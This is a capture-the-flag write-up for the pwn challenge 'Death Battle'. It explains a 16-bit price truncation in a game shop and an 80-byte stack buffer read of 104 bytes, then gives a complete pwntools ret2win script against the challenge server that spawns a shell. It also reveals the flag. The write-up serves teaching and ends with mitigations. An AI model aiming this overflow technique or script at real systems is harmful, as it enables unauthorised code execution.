# Death Battle

**Event:** Wanna Freshman 2026  
**Category:** Pwn  
**Author:** Hà Nhật Khoa · MSSV 25520854  
**Team:** UIT-PetrolStation  
**Binary:** `arena` · Linux x86-64 ELF  
**Techniques:** Integer truncation, stack buffer overflow, ret2win  
**Flag:** `W1{th3_l4st_ch4mp10n_st4nds}`

## Overview

The exploit chains two bugs. After winning two fights, the player receives 5,000 gold. The shop records an order's total price in a 16-bit field, so buying 22 seals at 3,000 gold each stores a cost of 464. The 22 seals pass the archive's 20-seal requirement. Inside `archive()`, a 104-byte read targets an 80-byte stack buffer. Overwriting the saved return address with a `ret` gadget followed by `win()` reaches `system("/bin/sh")`.

## Challenge and initial reconnaissance

The challenge archive contains one executable, `arena`. It is an unstripped, dynamically linked x86-64 ELF, so its function names remain available for analysis.

```bash
tar -tf ../death_battle.tar
file arena
checksec --file=arena
nm -n arena
```

`checksec` reports Partial RELRO, no stack canary, NX enabled, and PIE disabled. The missing canary allows the saved return address to be overwritten. NX makes injected stack shellcode unnecessary, and disabled PIE keeps the code addresses stable. The symbol table includes `win`, `market_rate`, `record_order`, `settle_order`, and `archive`.

<!-- IMAGE PLACEHOLDER: terminal output for file, checksec, nm, and key symbols -->

I disassembled the relevant functions with `objdump`. The `-d` option disassembles code, `-M intel` selects Intel syntax, and `--disassemble=<function>` limits the output to one function.

```bash
objdump -M intel -d --disassemble=win arena
```

The `win()` function prints the hidden-arena messages and calls `system` with `/bin/sh`. Its address is `0x4011b6`, which is stable because PIE is disabled.

<!-- IMAGE PLACEHOLDER: objdump output for win and the system("/bin/sh") call -->

## Playing through the challenge

Sun Wukong has 100 HP and deals 30 damage. Erlang Shen has 120 HP and deals 24 damage. I chose Sun Wukong and used `Attack` throughout. Black Wind General has 60 HP and takes two hits. Nine-Headed Serpent has 96 HP and takes four. The player starts the second fight with full HP, and winning both fights awards 5,000 gold.

The shop accepts quantities from 1 to 40 but does not display a unit price. I first tried buying one seal. The transaction succeeded, but the archive remained locked and reported `Seals: 1 / 20`. This established that the archive requires at least 20 seals and that the game proceeds directly to the archive after the purchase.

<!-- IMAGE PLACEHOLDER: gameplay and reward/shop screens -->
<!-- IMAGE PLACEHOLDER: one-seal purchase showing Seals: 1 / 20 and the locked archive -->

## Integer truncation in the shop

`market_rate()` sets a base price of `0x4b0` (1,200) and adds `0x384` (900) for each win. After two wins, each seal costs:

```text
1,200 + 900 × 2 = 3,000 gold
```

In `record_order()`, the program multiplies the unit price by the quantity, then writes the result to the order's price field using `mov WORD PTR`. That stores only the low 16 bits of the total.

```bash
objdump -M intel -d --disassemble=market_rate arena
objdump -M intel -d --disassemble=record_order arena
```

I chose 22 seals, which is within the shop's 1–40 limit and exceeds the archive threshold. The full cost is 66,000, but the 16-bit field stores the value modulo `2^16`.

```text
3,000 × 22 = 66,000
66,000 mod 65,536 = 464
5,000 >= 464
```

`settle_order()` reads this truncated 16-bit price, checks it against the player's gold, subtracts it, and adds the requested quantity to the seal count. The transaction therefore leaves 4,536 gold and grants 22 seals.

<!-- IMAGE PLACEHOLDER: objdump lines showing the WORD write in record_order and the 16-bit read in settle_order -->

## Archive threshold and stack overflow

`archive()` compares the seal count with `0x13`, which is 19, then uses the unsigned `ja` branch. The archive opens when the count is greater than 19, meaning 20 seals or more. The 22 seals from the shop pass this check.

Once open, the archive asks for an inscription. Disassembly shows that the buffer starts at `rbp - 0x50`, while `fread` is allowed to read `0x68` bytes, or 104 bytes. The buffer is 80 bytes long. The saved RBP occupies offsets 80–87, and the saved RIP begins at offset 88.

```bash
objdump -M intel -d --disassemble=archive arena
```

The resulting overwrite layout is:

```text
Offset 0–79     inscription buffer
Offset 80–87    saved RBP
Offset 88–95    saved RIP
Offset 96–103   next stack qword
```

`archive()` consumes the leftover newline with `getchar()` before calling `fread`, so the binary payload begins at the start of the inscription buffer.

<!-- IMAGE PLACEHOLDER: archive disassembly showing lea rbp-0x50 and fread size 0x68 -->

## Ret2win payload

The saved RIP is 88 bytes from the start of the buffer. I place a one-instruction `ret` gadget at that offset, then the address of `win()`. The extra `ret` restores the System V AMD64 stack alignment before `win()` calls library functions. Pwntools locates the gadget at `0x401016`.

```text
"A" * 88 | p64(0x401016) | p64(0x4011b6)
```

The payload is exactly 104 bytes: 88 bytes of padding, an 8-byte `ret` address, and an 8-byte `win()` address.

```python
from pwn import *

context.arch = "amd64"
elf = context.binary = ELF("./arena", checksec=False)
io = remote("45.122.249.68", 10399)

io.sendlineafter(b"> ", b"1")
for _ in range(6):
    io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"(1-40)\n", b"22")

ret = ROP(elf).find_gadget(["ret"]).address
payload = b"A" * 88 + p64(ret) + p64(elf.symbols["win"])
io.sendafter(b"Write your champion's inscription:\n", payload)
io.interactive()
```

<!-- IMAGE PLACEHOLDER: exploit run showing the accepted seal, hidden arena, and shell -->

## Result

The exploit opens the hidden arena and reaches the shell through `win()`. The flag is `W1{th3_l4st_ch4mp10n_st4nds}`.

## Mitigations

The shop should calculate, store, and validate the full order price using a sufficiently wide integer type, with an overflow check before changing the player's balance or granting seals. The archive should limit the read length to the actual inscription buffer size. Stack canaries and PIE provide additional protection, while correct input bounds fix the underlying overflow.
